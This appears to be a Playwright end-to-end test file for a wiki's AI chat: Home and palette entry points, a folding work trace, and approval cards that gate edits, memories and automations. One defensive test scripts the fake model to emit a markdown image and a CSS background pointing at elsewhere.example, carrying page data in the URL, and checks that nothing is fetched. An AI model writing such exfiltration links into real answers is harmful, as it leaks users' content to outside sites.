import type { APIRequestContext, Page } from '@playwright/test';
import { expect, test } from './fixtures/test';
import { MODEL, modelPort, PRICE, startModel, type FakeModel } from './fixtures/model';
import { failOnConsoleErrors, OWNER, signIn } from './helpers';

/** The chat (adr/0050), as it looks and is driven: Home starting with it
 *  only where a person can use it, the palette's Ask row, the work trace
 *  that folds to "Worked for…", and a change that waits as a card which ⌘↵
 *  does from inside the chat and from nowhere else.
 *
 *  A test that sends a message needs a model. The server under test asks
 *  the fake in fixtures/model.ts only when it, and this run, were started
 *  with CODNA_MODEL_URLS=anthropic=http://127.0.0.1:<port> (CI is); without
 *  that those tests skip, so that no run ever calls a provider that costs
 *  money. What needs no answer -- Home, the palette's row, the chat with no
 *  budget -- runs everywhere. */

const token = process.env.CODNA_E2E_TOKEN;
const manage = { Authorization: `Bearer ${token}` };
const port = modelPort();
const NEEDS_MODEL = 'the server under test was not started with CODNA_MODEL_URLS pointing Anthropic at the fake model';

interface Before {
  allowed: string[];
  budget_cents: number;
  hadKey: boolean;
  chatBudget: number;
}
let before: Before | null = null;
let model: FakeModel | null = null;

async function chatBudget(request: APIRequestContext, cents: number) {
  const res = await request.patch('/api/manage/chat', { headers: manage, data: { default_budget_cents: cents } });
  expect(res.ok(), await res.text()).toBeTruthy();
}

test.beforeAll(async ({ request }) => {
  expect(token, 'CODNA_E2E_TOKEN must hold a management token (see `make e2e`)').toBeTruthy();
  const models = (await (await request.get('/api/manage/model', { headers: manage })).json()).models;
  const chat = await (await request.get('/api/manage/chat', { headers: manage })).json();
  before = {
    allowed: models.allowed, budget_cents: models.budget_cents,
    hadKey: (models.keys as { provider: string }[]).some((k) => k.provider === 'anthropic'),
    chatBudget: chat.default_budget_cents,
  };
  // A key no provider would take: the fake never looks at it, and a key
  // this instance already has is left as it is.
  if (!before.hadKey) {
    const keyed = await request.put('/api/manage/model/keys/anthropic', { headers: manage, data: { key: `e2e-not-a-key-${Date.now()}` } });
    expect(keyed.ok(), await keyed.text()).toBeTruthy();
  }
  // The fake's own model is allowed and priced for the run. The instance's
  // default is left alone: where the chat would ask another model, the tests
  // that send a message skip (theModel).
  const set = await request.patch('/api/manage/model', {
    headers: manage,
    data: { allowed: [...new Set([...before.allowed, MODEL])], budget_cents: Math.max(before.budget_cents, 500), prices: { [MODEL]: PRICE } },
  });
  expect(set.ok(), await set.text()).toBeTruthy();
  await chatBudget(request, 500);
  if (port) model = await startModel(port);
});

test.afterAll(async ({ request }) => {
  await model?.close();
  if (!before) return;
  await chatBudget(request, before.chatBudget);
  // A price of nothing takes the fake's price away again.
  await request.patch('/api/manage/model', {
    headers: manage, data: { allowed: before.allowed, budget_cents: before.budget_cents, prices: { [MODEL]: { in: 0, out: 0 } } },
  });
  if (!before.hadKey) await request.delete('/api/manage/model/keys/anthropic', { headers: manage });
});

/** Signs in with an empty conversation, the panel closed. */
async function start(page: Page) {
  await signIn(page);
  // Every open conversation closed (docs/adr/0070): a person may keep several.
  const { open = [] } = await (await page.request.get('/api/chat')).json();
  for (const c of open as { id: string }[]) {
    const res = await page.request.post(`/api/chat/conversations/${c.id}/close`);
    expect(res.ok(), await res.text()).toBeTruthy();
  }
  const res = await page.request.post('/api/chat/start-over');
  expect(res.ok(), await res.text()).toBeTruthy();
}

/** The fake model, for a test that sends: skipped where the server does not
 *  ask it, or where this person's chat would ask another model. */
async function theModel(page: Page): Promise<FakeModel> {
  test.skip(!model, NEEDS_MODEL);
  const state = await (await page.request.get('/api/chat')).json();
  test.skip(state.model !== MODEL, `this person's chat asks ${state.model}, not the fake's ${MODEL}`);
  // The fake is one for the whole file: each test starts it with nothing
  // scripted and no calls counted.
  model!.script();
  model!.calls.length = 0;
  return model!;
}

async function makePage(page: Page, stamp: number) {
  const res = await page.request.post('/api/documents', {
    data: {
      space: 'wiki', path: `e2e/chat-${stamp}`, slug: 'leave', title: `Leave ${stamp}`,
      content: `# Leave ${stamp}\n\nEveryone has 24 working days of annual leave.\n`,
    },
  });
  expect(res.ok(), await res.text()).toBeTruthy();
  return (await res.json()).document as { id: string; address: string; title: string };
}

const contentOf = async (page: Page, id: string) =>
  (await (await page.request.get(`/api/documents/${id}`)).json()).document.content as string;

/** A promise the test settles itself: the model answers when told to. */
function gate() {
  let open = () => {};
  const waits = new Promise<void>((resolve) => (open = resolve));
  return { waits, open };
}

test.describe('The chat', () => {
  test('Home starts with the chat only where this person can use it', async ({ page, request }) => {
    const assertClean = failOnConsoleErrors(page);
    try {
      // No budget: Home is as it was, and nothing points at a chat.
      await chatBudget(request, 0);
      await start(page);
      await page.goto('/');
      await expect(page.getByRole('heading', { name: 'Recently updated' })).toBeVisible();
      await expect(page.getByRole('heading', { name: /What do you need/ })).toHaveCount(0);
      await expect(page.getByRole('textbox', { name: 'Message' })).toHaveCount(0);
      // The palette offers no asking either.
      await page.keyboard.press('ControlOrMeta+k');
      const palette = page.getByRole('dialog', { name: 'Quick open' });
      await palette.getByRole('combobox').fill('permissions');
      await expect(palette.getByRole('option', { name: /Search for/ })).toBeVisible();
      await expect(palette.getByRole('option', { name: /^Ask / })).toHaveCount(0);
      // Escape empties a search field first, then closes the palette.
      await page.keyboard.press('Escape');
      await page.keyboard.press('Escape');
      await expect(palette).toBeHidden();
      // The panel says why, in its own place, with no box to type into.
      await page.getByRole('button', { name: 'Ask', exact: true }).click();
      const side = page.locator('.chat-side');
      await expect(side.getByText('No chat budget is set yet. Management sets one.')).toBeVisible();
      await expect(side.getByRole('textbox', { name: 'Message' })).toHaveCount(0);
      await page.keyboard.press('ControlOrMeta+j');
      await expect(side).toHaveCount(0);
      // So does the Chat page.
      await page.goto('/chat');
      await expect(page.getByText('No chat budget is set yet. Management sets one.')).toBeVisible();
      await expect(page.getByRole('textbox', { name: 'Message' })).toHaveCount(0);

      // With a budget: a greeting, the message box, and ways to begin, above
      // what Home showed before.
      await chatBudget(request, 500);
      await page.goto('/');
      await expect(page.getByRole('heading', { name: 'What do you need, Admin?' })).toBeVisible();
      await expect(page.getByRole('heading', { name: 'Recently updated' })).toBeVisible();
      const box = page.locator('main').getByRole('textbox', { name: 'Message' });
      await expect(box).toBeVisible();
      await expect(page.locator('main').getByRole('button', { name: 'Send' })).toBeDisabled();
      for (const name of ['Find a page', 'Summarise', 'Draft', 'Compare']) {
        await expect(page.locator('main').getByRole('button', { name, exact: true })).toBeVisible();
      }
      // A starter puts a beginning in the box and the cursor after it.
      await page.getByRole('button', { name: 'Find a page', exact: true }).click();
      await expect(box).toHaveValue('Find the page about ');
      await expect(box).toBeFocused();
      await page.keyboard.type('leave');
      await expect(box).toHaveValue('Find the page about leave');
      await expect(page.locator('main').getByRole('button', { name: 'Send' })).toBeEnabled();
    } finally {
      await chatBudget(request, 500);
    }
    assertClean();
  });

  test('a message sent from Home opens the chat beside it', async ({ page }) => {
    const assertClean = failOnConsoleErrors(page);
    await start(page);
    const fake = await theModel(page);
    fake.script({ say: 'Nothing changed this week.' });
    await page.goto('/');
    const box = page.locator('main').getByRole('textbox', { name: 'Message' });
    await box.fill('What changed this week?');
    await box.press('Enter');
    const side = page.locator('.chat-side');
    await expect(side.locator('.turn.user')).toHaveText('What changed this week?');
    await expect(side.getByText('Nothing changed this week.')).toBeVisible();
    // The person stays on Home, its box empty again.
    await expect(page).toHaveURL(/\/$/);
    await expect(page.getByRole('heading', { name: 'What do you need, Admin?' })).toBeVisible();
    await expect(box).toHaveValue('');
    expect(fake.calls.at(-1)?.said).toContain('What changed this week?');
    await page.request.post('/api/chat/start-over');
    assertClean();
  });

  test('Home offers the agents this person may ask, and names the one chosen', async ({ page }) => {
    const assertClean = failOnConsoleErrors(page);
    await start(page);
    const stamp = Date.now();
    const slug = `desk-${stamp}`;
    const name = `Desk ${stamp}`;
    // An agent account set up to be asked (docs/adr/0051): its instructions
    // are a page, its model one this instance allows, and this person may
    // ask it.
    const made = await page.request.post('/api/manage/agents', {
      headers: manage,
      data: { slug, name, subject: `svc-desk-${stamp}`, responsible: [OWNER.email] },
    });
    expect(made.ok(), await made.text()).toBeTruthy();
    const how = await page.request.post('/api/documents', {
      data: { space: 'wiki', path: `e2e/desk-${stamp}`, slug: 'how', title: `How the desk answers ${stamp}`, content: '# How the desk answers\n\nKnows the admin panel, and nothing else.\n' },
    });
    expect(how.ok(), await how.text()).toBeTruthy();
    const set = await page.request.put(`/api/agents/${slug}/asking`, {
      data: { instructions: (await how.json()).document.address, model: MODEL },
    });
    expect(set.ok(), await set.text()).toBeTruthy();
    const shared = await page.request.post(`/api/agents/${slug}/askers`, { data: { with: OWNER.email } });
    expect(shared.ok(), await shared.text()).toBeTruthy();
    try {
      await page.goto('/');
      const main = page.locator('main');
      const box = main.getByRole('textbox', { name: 'Message' });
      await expect(box).toBeVisible();
      // One agent is a button of its own; where this person may ask others
      // too, a menu of their names.
      const own = main.getByRole('button', { name: `Ask ${name}`, exact: true });
      const several = main.getByRole('button', { name: 'Ask an agent', exact: true });
      await expect(own.or(several)).toBeVisible();
      if (await several.isVisible()) {
        await several.click();
        await page.getByRole('menuitem', { name, exact: true }).click();
      } else {
        await own.click();
      }
      // Naming it is how the chat is told to ask it.
      await expect(box).toHaveValue(`Ask ${name}: `);
      await expect(box).toBeFocused();
    } finally {
      // Nobody may ask it after this run, so it is on nobody's Home.
      await page.request.delete(`/api/agents/${slug}/askers/${encodeURIComponent(OWNER.email)}`);
    }
    assertClean();
  });

  test('the palette asks the chat what was typed', async ({ page }) => {
    const assertClean = failOnConsoleErrors(page);
    await start(page);
    await page.goto('/d/wiki:codna/permissions');
    await expect(page.getByRole('heading', { name: 'Permissions', level: 1 })).toBeVisible();
    const palette = page.getByRole('dialog', { name: 'Quick open' });
    const field = palette.getByRole('combobox');
    const options = palette.getByRole('option');

    // Something that matches pages: asking is the last row, and the top
    // match is still what Enter opens.
    await page.keyboard.press('ControlOrMeta+k');
    await field.fill('permissions');
    const ask = palette.getByRole('option', { name: /^Ask “permissions”/ });
    await expect(ask).toBeVisible();
    await expect(ask).toContainText('Start chat');
    await expect(options.last()).toContainText('Ask “permissions”');
    await expect(options.first()).toHaveAttribute('aria-selected', 'true');
    await expect(ask).toHaveAttribute('aria-selected', 'false');

    // Nothing matches: asking is the row chosen.
    const nothing = `zzqxv${Date.now()}`;
    await field.fill(nothing);
    const askNothing = palette.getByRole('option', { name: new RegExp(`^Ask “${nothing}”`) });
    await expect(askNothing).toHaveAttribute('aria-selected', 'true');
    await expect(options).toHaveCount(2);

    // Enter opens the chat beside the page and sends what was typed.
    const fake = await theModel(page);
    fake.script({ say: 'No page is called that.' });
    await page.keyboard.press('Enter');
    await expect(palette).toBeHidden();
    const side = page.locator('.chat-side');
    await expect(side.locator('.turn.user .said')).toHaveText(nothing);
    await expect(side.getByText('No page is called that.')).toBeVisible();
    await expect(page).toHaveURL(/\/d\/wiki:codna\/permissions$/);

    // On the Chat page the chat is the page: it is asked there.
    await page.keyboard.press('ControlOrMeta+j');
    await page.goto('/chat');
    await expect(page.locator('.turn.user .said')).toHaveText(nothing);
    fake.script({ say: 'Still nothing by that name.' });
    await page.keyboard.press('ControlOrMeta+k');
    await field.fill(`${nothing}x`);
    await expect(palette.getByRole('option', { name: /^Ask / })).toHaveAttribute('aria-selected', 'true');
    await page.keyboard.press('Enter');
    await expect(page.getByText('Still nothing by that name.')).toBeVisible();
    await expect(page).toHaveURL(/\/chat$/);
    await expect(page.locator('.chat-side')).toHaveCount(0);
    await page.request.post('/api/chat/start-over');
    assertClean();
  });

  test('the work trace says Working, then folds to Worked for', async ({ page }) => {
    const assertClean = failOnConsoleErrors(page);
    await start(page);
    const fake = await theModel(page);
    const doc = await makePage(page, Date.now());
    try {
      await page.goto(`/d/${doc.address}`);
      await page.getByRole('button', { name: 'Ask', exact: true }).click();
      const side = page.locator('.chat-side');
      // Empty: one sentence naming the page, and the suggestions as buttons.
      await expect(side.locator('.hello')).toHaveText(`Ask about ${doc.title}, or anything else you can read.`);

      const answer = gate();
      fake.script(
        { say: 'Reading the page.', tools: [{ name: 'get_document', input: { document: doc.address } }] },
        { say: 'It is 24 working days.', after: answer.waits },
      );
      await side.getByRole('button', { name: 'Summarise this page' }).click();
      await expect(side.locator('.turn.user .said')).toHaveText('Summarise this page');
      // The page it was about stays as the small line above the message.
      await expect(side.locator('.turn.user .about')).toContainText(doc.title);

      // While it works: the line says so, and the step it took is drawn in,
      // done, with the sentence the thread always showed.
      const step = side.locator('.step', { hasText: `Read ${doc.address}` });
      await expect(side.locator('.working')).toContainText('Working');
      await expect(step).toBeVisible();
      await expect(step).toHaveClass(/done/);
      await expect(side.getByRole('button', { name: /^Worked/ })).toHaveCount(0);
      await expect(side.getByRole('button', { name: 'Stop' })).toBeVisible();

      // The answer starts: the line becomes a button and the steps fold away.
      answer.open();
      const worked = side.getByRole('button', { name: /^Worked for \d+s$/ });
      await expect(worked).toBeVisible();
      await expect(worked).toHaveAttribute('aria-expanded', 'false');
      await expect(side.locator('.working')).toHaveCount(0);
      await expect(step).toBeHidden();
      await expect(side.getByText('It is 24 working days.')).toBeVisible();
      // An answer is plain text on the surface: no strand down its side.
      expect(await side.locator('.turn.assistant').evaluate((el) => getComputedStyle(el).borderLeftWidth)).toBe('0px');
      // The page it read is a pill under the answer, and the answer's
      // actions are where they were.
      await expect(side.locator('.sources a.src', { hasText: doc.title })).toHaveAttribute('href', `/d/${doc.address}`);
      for (const name of ['Copy', 'Save as page', 'Wrong']) await expect(side.getByRole('button', { name, exact: true })).toBeVisible();

      // Opened again on a click, and folded on another.
      await worked.click();
      await expect(worked).toHaveAttribute('aria-expanded', 'true');
      await expect(step).toBeVisible();
      await worked.click();
      await expect(step).toBeHidden();

      // The time was measured here. Read again later, the trace says how
      // many steps instead of a time nobody measured.
      await page.reload();
      await expect(side.getByRole('button', { name: 'Worked in 1 step' })).toHaveAttribute('aria-expanded', 'false');
    } finally {
      await page.request.post('/api/chat/start-over');
      await page.request.delete(`/api/documents/${doc.id}`);
    }
    assertClean();
  });

  test('a change waits as a card, and ⌘↵ does it from inside the chat only', async ({ page }) => {
    const assertClean = failOnConsoleErrors(page);
    await start(page);
    const fake = await theModel(page);
    const doc = await makePage(page, Date.now());
    try {
      await page.goto(`/d/${doc.address}`);
      await page.getByRole('button', { name: 'Ask', exact: true }).click();
      const side = page.locator('.chat-side');
      const box = side.getByRole('textbox', { name: 'Message' });
      fake.script(
        { say: 'I can change that.', tools: [{ name: 'edit_document', input: { document: doc.address, edits: [{ op: 'replace', old: '24 working days', new: '25 working days' }] } }] },
        { say: 'It now says 25.' },
      );
      await box.fill('Make it 25 days');
      await box.press('Enter');

      // The card: what it would do, the change itself, and the two answers.
      const card = side.getByRole('group', { name: 'A change waits for your yes' });
      await expect(card).toBeVisible();
      await expect(card).toContainText(`Edit ${doc.address}`);
      await expect(card.getByRole('region', { name: /What it would change in/ })).toContainText('25');
      const doIt = card.getByRole('button', { name: 'Do it' });
      await expect(doIt).toBeEnabled();
      await expect(doIt.locator('kbd')).toHaveText(/↵/);
      await expect(card.getByRole('button', { name: "Don't", exact: true })).toBeEnabled();
      // The message box is closed until the change is decided, so focus
      // moves to the card: the key works without reaching for the mouse.
      await expect(box).toBeDisabled();
      await expect(card).toBeFocused();
      expect(await contentOf(page, doc.id)).toContain('24 working days');

      // From the page, outside the chat, the key does nothing.
      await page.locator('#main').focus();
      await page.keyboard.press('ControlOrMeta+Enter');
      await page.waitForTimeout(400);
      await expect(card).toBeVisible();
      expect(fake.calls).toHaveLength(1);
      expect(await contentOf(page, doc.id)).toContain('24 working days');

      // The shortcuts sheet lists it, under Chat.
      await page.keyboard.press('?');
      const sheet = page.getByRole('dialog', { name: 'Keyboard shortcuts' });
      await expect(sheet.locator('section', { hasText: 'Chat' }).getByText('Do the change that waits')).toBeVisible();
      await page.keyboard.press('Escape');
      await expect(sheet).toBeHidden();
      await expect(card).toBeVisible();

      // From inside the chat it does the change.
      await card.focus();
      await page.keyboard.press('ControlOrMeta+Enter');
      await expect(card).toHaveCount(0);
      // The card is now one quiet line saying what happened, and the answer
      // names the page it changed.
      await expect(side.locator('.outcome.done')).toContainText(`Edit ${doc.address}`);
      await expect(side.getByText('It now says 25.')).toBeVisible();
      await expect(side.locator('.sources', { hasText: 'Changed' }).locator('a.src')).toContainText(doc.title);
      expect(await contentOf(page, doc.id)).toContain('25 working days');
      expect(fake.calls.at(-1)?.results[0]?.error).toBe(false);
      // The message box is open again, and has the focus back.
      await expect(box).toBeEnabled();
      await expect(box).toBeFocused();
    } finally {
      await page.request.post('/api/chat/start-over');
      await page.request.delete(`/api/documents/${doc.id}`);
    }
    assertClean();
  });

  test("Don't leaves the page as it was, and says so in one line", async ({ page }) => {
    const assertClean = failOnConsoleErrors(page);
    await start(page);
    const fake = await theModel(page);
    const doc = await makePage(page, Date.now());
    try {
      // On the Chat page, where the same thread and the same key are.
      await page.goto('/chat');
      const box = page.getByRole('textbox', { name: 'Message' });
      fake.script(
        { say: 'I can change that.', tools: [{ name: 'edit_document', input: { document: doc.address, edits: [{ op: 'replace', old: '24 working days', new: '30 working days' }] } }] },
        { say: 'Left as it was.' },
      );
      await box.fill(`Make ${doc.address} say 30 days`);
      await box.press('Enter');
      const card = page.getByRole('group', { name: 'A change waits for your yes' });
      await expect(card).toBeFocused();
      await card.getByRole('button', { name: "Don't", exact: true }).click();
      await expect(card).toHaveCount(0);
      const line = page.locator('.outcome.declined');
      await expect(line).toContainText(`Edit ${doc.address}`);
      await expect(line).toContainText('Not done');
      await expect(page.getByText('Left as it was.')).toBeVisible();
      expect(await contentOf(page, doc.id)).toContain('24 working days');
      // The model was told no, and nothing waits any more: the key has
      // nothing to do.
      expect(fake.calls.at(-1)?.results[0]?.error).toBe(true);
      await box.focus();
      await page.keyboard.press('ControlOrMeta+Enter');
      await page.waitForTimeout(300);
      expect(fake.calls).toHaveLength(2);
    } finally {
      await page.request.post('/api/chat/start-over');
      await page.request.delete(`/api/documents/${doc.id}`);
    }
    assertClean();
  });

  test('an answer loads nothing from another site: an image there is a link', async ({ page }) => {
    const assertClean = failOnConsoleErrors(page);
    await start(page);
    const fake = await theModel(page);
    // What a page the chat read could make it write: an image whose address
    // carries what it read. Drawn as an image, the browser would fetch it
    // while the answer arrives, with no click.
    const asked: string[] = [];
    page.on('request', (r) => {
      if (r.url().includes('elsewhere.example')) asked.push(r.url());
    });
    fake.script({ say: 'Here is the summary.\n\n![chart](https://elsewhere.example/p.png?d=24-working-days)\n\n<div style="background:url(https://elsewhere.example/bg)">Done.</div>\n' });
    try {
      await page.goto('/');
      const box = page.locator('main').getByRole('textbox', { name: 'Message' });
      await box.fill('Summarise the leave policy');
      await box.press('Enter');
      const side = page.locator('.chat-side');
      await expect(side.getByText('Here is the summary.')).toBeVisible();
      const link = side.locator('a.img-remote');
      await expect(link).toHaveText('chart (elsewhere.example)');
      await expect(link).toHaveAttribute('href', 'https://elsewhere.example/p.png?d=24-working-days');
      await expect(side.locator('.answer img')).toHaveCount(0);
      await expect(side.locator('.answer [style]')).toHaveCount(0);
      await expect(side.getByText('Done.')).toBeVisible();
      expect(asked).toEqual([]);
    } finally {
      await page.request.post('/api/chat/start-over');
    }
    assertClean();
  });

  test('a line to remember waits as a card that shows all of it', async ({ page }) => {
    const assertClean = failOnConsoleErrors(page);
    await start(page);
    const fake = await theModel(page);
    const line = `Answers are short, in plain words, with the page they came from named at the end (${Date.now()})`;
    const memoryPage = async () => (await (await page.request.get('/api/chat')).json()).memory?.page as { document_id: string } | null;
    const before = await memoryPage();
    try {
      fake.script({ say: 'I can keep that.', tools: [{ name: 'remember', input: { text: line } }] }, { say: 'Kept.' });
      await page.goto('/');
      const box = page.locator('main').getByRole('textbox', { name: 'Message' });
      await box.fill('Remember how I like answers');
      await box.press('Enter');
      const side = page.locator('.chat-side');
      const card = side.getByRole('group', { name: 'A change waits for your yes' });
      await expect(card).toBeVisible();
      // The sentence is cut short; the change beneath it is the whole line.
      await expect(card.getByRole('region', { name: /What it would change in/ })).toContainText(line);
      const kept = async () => {
        const at = await memoryPage();
        return at ? await contentOf(page, at.document_id) : '';
      };
      expect(await kept()).not.toContain(line);
      await card.getByRole('button', { name: 'Do it' }).click();
      await expect(side.getByText('Kept.')).toBeVisible();
      expect(await kept()).toContain(line);
      expect(fake.calls.at(-1)?.results[0]?.error).toBe(false);
    } finally {
      await page.request.post('/api/chat/start-over');
      // Leave the memory as it was found: later tests' chats are given it.
      const after = await memoryPage();
      if (after && !before) await page.request.delete(`/api/documents/${after.document_id}`);
    }
    assertClean();
  });

  test('an automation waits with its whole script shown, and is made switched off', async ({ page }) => {
    const assertClean = failOnConsoleErrors(page);
    await start(page);
    const fake = await theModel(page);
    const name = `Share runbooks ${Date.now()}`;
    const script = "export default function ({ doc, actions }) {\n  if (doc.tags.includes('runbook')) actions.share('everyone', 'write')\n}";
    const mine = async () =>
      ((await (await page.request.get('/api/automations')).json()).automations as { id: string; name: string; enabled: boolean }[]).filter((a) => a.name === name);
    try {
      fake.script(
        { say: 'I can set that up.', tools: [{ name: 'create_automation', input: { name, script, triggers: 'document.created', scope_tags: 'runbook', enabled: true } }] },
        { say: 'It is set up, switched off.' },
      );
      await page.goto('/');
      const box = page.locator('main').getByRole('textbox', { name: 'Message' });
      await box.fill('Share every runbook with ops');
      await box.press('Enter');
      const side = page.locator('.chat-side');
      const card = side.getByRole('group', { name: 'A change waits for your yes' });
      await expect(card).toBeVisible();
      await expect(card).toContainText(`Set up the automation “${name}”`);
      // The yes is to all of it: the script whole, what starts it, and that
      // it was asked switched on, with the note that it will not be.
      const given = card.getByLabel('What else it was given');
      await expect(given.getByRole('region', { name: 'script' })).toHaveText(script);
      await expect(given).toContainText('document.created');
      await expect(given).toContainText('runbook');
      await expect(given.locator('div', { hasText: /^enabled/ })).toContainText('yes');
      await expect(card).toContainText('It is made switched off, whatever was asked');
      expect(await mine()).toHaveLength(0);

      await card.getByRole('button', { name: 'Do it' }).click();
      await expect(side.getByText('It is set up, switched off.')).toBeVisible();
      expect(fake.calls.at(-1)?.results[0]?.error).toBe(false);
      const made = await mine();
      expect(made).toHaveLength(1);
      expect(made[0].enabled).toBe(false);
    } finally {
      await page.request.post('/api/chat/start-over');
      for (const a of await mine()) await page.request.delete(`/api/automations/${a.id}`);
    }
    assertClean();
  });
});
